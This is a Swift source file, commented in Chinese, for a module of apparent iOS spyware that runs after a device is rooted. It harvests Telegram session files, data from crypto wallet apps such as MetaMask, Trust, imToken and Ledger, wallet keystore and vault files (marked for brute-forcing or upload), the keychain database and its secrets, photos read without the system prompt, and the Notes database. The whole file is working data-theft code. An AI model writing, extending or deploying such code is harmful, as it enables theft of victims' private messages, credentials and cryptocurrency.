import Foundation
import Photos
import UIKit

/// 拿到 root 之后的采集面
/// 覆盖：Telegram 会话容器、钱包 App 沙盒、钥匙串数据库、相册、备忘录、剪贴板
final class Loot {
    static let shared = Loot()

    private let fm = FileManager.default
    private let chain = Chain.shared

    // 目标 App：bundle id -> 语义
    private let targets: [String: String] = [
        "ph.telegra.Telegraph": "telegram",
        "org.telegram.messenger": "telegram",
        "org.thunderdog.challegram": "telegram",
        "im.token.app": "imtoken",
        "com.global.wallet.ios": "tokenpocket",
        "com.tronlink.hdwallet": "tronlink",
        "io.metamask.MetaMask": "metamask",
        "com.trustwallet.app": "trust",
        "com.bitpie.wallet": "bitpie",
        "pro.tokenpocket.wallet": "tp",
        "com.ledger.live": "ledger",
    ]

    /// 容器枚举：/var/mobile/Containers/{Data,Bundle}/Application/<UUID>/
    func containers() -> [(bundle: String, kind: String, path: String)] {
        var out: [(String, String, String)] = []
        let roots = [
            ("/var/mobile/Containers/Data/Application", "data"),
            ("/var/mobile/Containers/Bundle/Application", "bundle"),
            ("/var/mobile/Containers/Shared/AppGroup", "group"),
        ]
        for (root, kind) in roots {
            guard let dirs = try? fm.contentsOfDirectory(atPath: root) else { continue }
            for d in dirs {
                let p = root + "/" + d
                let plist = p + "/.com.apple.mobile_container_manager.metadata.plist"
                if let meta = NSDictionary(contentsOfFile: plist),
                   let bid = meta["MCMMetadataIdentifier"] as? String {
                    out.append((bid, kind, p))
                } else if let sub = try? fm.contentsOfDirectory(atPath: p) {
                    // bundle 容器：直接是 xxx.app
                    for s in sub where s.hasSuffix(".app") {
                        let info = p + "/" + s + "/Info.plist"
                        if let i = NSDictionary(contentsOfFile: info),
                           let bid = i["CFBundleIdentifier"] as? String {
                            out.append((bid, kind, p + "/" + s))
                        }
                    }
                }
            }
        }
        return out
    }

    /// Telegram：postbox / tgnet / tdata / 缓存库
    func telegram() -> [(String, Data)] {
        var files: [(String, Data)] = []
        let keys = ["postbox", "tgnet", "tdata", "key_datas", "cache4", "account-", ".dat"]
        for c in containers() where targets[c.bundle] == "telegram" || c.kind == "group" {
            guard let walker = fm.enumerator(atPath: c.path) else { continue }
            for case let rel as String in walker {
                let low = rel.lowercased()
                guard keys.contains(where: { low.contains($0) }) else { continue }
                let full = c.path + "/" + rel
                if let attrs = try? fm.attributesOfItem(atPath: full),
                   let size = attrs[.size] as? Int, size > 0, size < 64 * 1024 * 1024,
                   let d = try? Data(contentsOf: URL(fileURLWithPath: full)) {
                    files.append((c.bundle + "/" + rel, d))
                }
            }
        }
        return files
    }

    /// 钱包：Documents / Library 里的 keystore、sqlite、json、plist
    func wallets() -> [(String, Data)] {
        var files: [(String, Data)] = []
        let exts = ["json", "sqlite", "db", "plist", "dat", "key", "txt"]
        for c in containers() {
            guard let tag = targets[c.bundle] else { continue }
            guard c.kind == "data" else { continue }
            guard let walker = fm.enumerator(atPath: c.path) else { continue }
            var budget = 500
            for case let rel as String in walker {
                if budget <= 0 { break }
                let ext = (rel as NSString).pathExtension.lowercased()
                guard exts.contains(ext) else { continue }
                let full = c.path + "/" + rel
                if let attrs = try? fm.attributesOfItem(atPath: full),
                   let size = attrs[.size] as? Int, size > 32, size < 8 * 1024 * 1024,
                   let d = try? Data(contentsOf: URL(fileURLWithPath: full)) {
                    files.append(("\(tag)/" + rel, d))
                    budget -= 1
                }
            }
        }
        return files
    }

    /// 钥匙串：root 下直接取数据库，同时用 SecItem 取本组可读项
    func keychain() -> (db: Data?, items: [[String: Any]]) {
        var db: Data?
        for p in ["/var/Keychains/keychain-2.db", chain.jbroot + "/var/Keychains/keychain-2.db"] {
            if let d = try? Data(contentsOf: URL(fileURLWithPath: p)), d.count > 1024 {
                db = d
                break
            }
        }
        var items: [[String: Any]] = []
        for cls in [kSecClassGenericPassword, kSecClassInternetPassword, kSecClassCertificate, kSecClassKey] {
            let q: [String: Any] = [
                kSecClass as String: cls,
                kSecReturnAttributes as String: true,
                kSecReturnData as String: true,
                kSecMatchLimit as String: kSecMatchLimitAll,
            ]
            var res: CFTypeRef?
            if SecItemCopyMatching(q as CFDictionary, &res) == errSecSuccess,
               let arr = res as? [[String: Any]] {
                for it in arr {
                    var o: [String: Any] = [:]
                    o["svc"] = it[kSecAttrService as String] ?? ""
                    o["acct"] = it[kSecAttrAccount as String] ?? ""
                    if let d = it[kSecValueData as String] as? Data {
                        o["data"] = d.base64EncodedString()
                    }
                    items.append(o)
                }
            }
        }
        return (db, items)
    }

    /// 钱包 vault 文件（MetaMask 系 / ETH keystore v3），交给 PinBrute 或上传服务端
    /// 返回 [(相对路径, 类型, 原始字节)]
    func vaults() -> [(String, String, Data)] {
        var out: [(String, String, Data)] = []
        let walletBids = targets.filter { $0.value != "telegram" }.keys
        for c in containers() where walletBids.contains(c.bundle) && c.kind == "data" {
            guard let walker = fm.enumerator(atPath: c.path) else { continue }
            var budget = 200
            for case let rel as String in walker {
                if budget <= 0 { break }
                guard (rel as NSString).pathExtension.lowercased() == "json" else { continue }
                let full = c.path + "/" + rel
                guard let d = try? Data(contentsOf: URL(fileURLWithPath: full)),
                      d.count > 80, d.count < 4 * 1024 * 1024 else { continue }
                guard let js = try? JSONSerialization.jsonObject(with: d) as? [String: Any] else { continue }
                var kind = ""
                if js["crypto"] != nil || js["Crypto"] != nil { kind = "keystore" }
                else if js["data"] != nil && js["iv"] != nil && js["salt"] != nil { kind = "metamask" }
                guard !kind.isEmpty else { continue }
                out.append((c.bundle + "/" + rel, kind, d))
                budget -= 1
            }
        }
        return out
    }

    /// 相册：root 后可直接读 DCIM（不走 PHPhotoLibrary，无系统弹窗）
    func photos(limit: Int = 300) -> [(String, Data)] {
        var out: [(String, Data)] = []
        let root = "/var/mobile/Media/DCIM"
        guard let walker = fm.enumerator(atPath: root) else { return out }
        for case let rel as String in walker {
            if out.count >= limit { break }
            let low = rel.lowercased()
            guard low.hasSuffix(".jpg") || low.hasSuffix(".jpeg") || low.hasSuffix(".png")
                    || low.hasSuffix(".heic") else { continue }
            let full = root + "/" + rel
            if let d = try? Data(contentsOf: URL(fileURLWithPath: full)), d.count < 16 * 1024 * 1024 {
                out.append((rel, d))
            }
        }
        return out
    }

    /// 备忘录：NoteStore.sqlite
    func notes() -> Data? {
        let p = "/var/mobile/Library/Notes/notes.sqlite"
        return try? Data(contentsOf: URL(fileURLWithPath: p))
    }
}
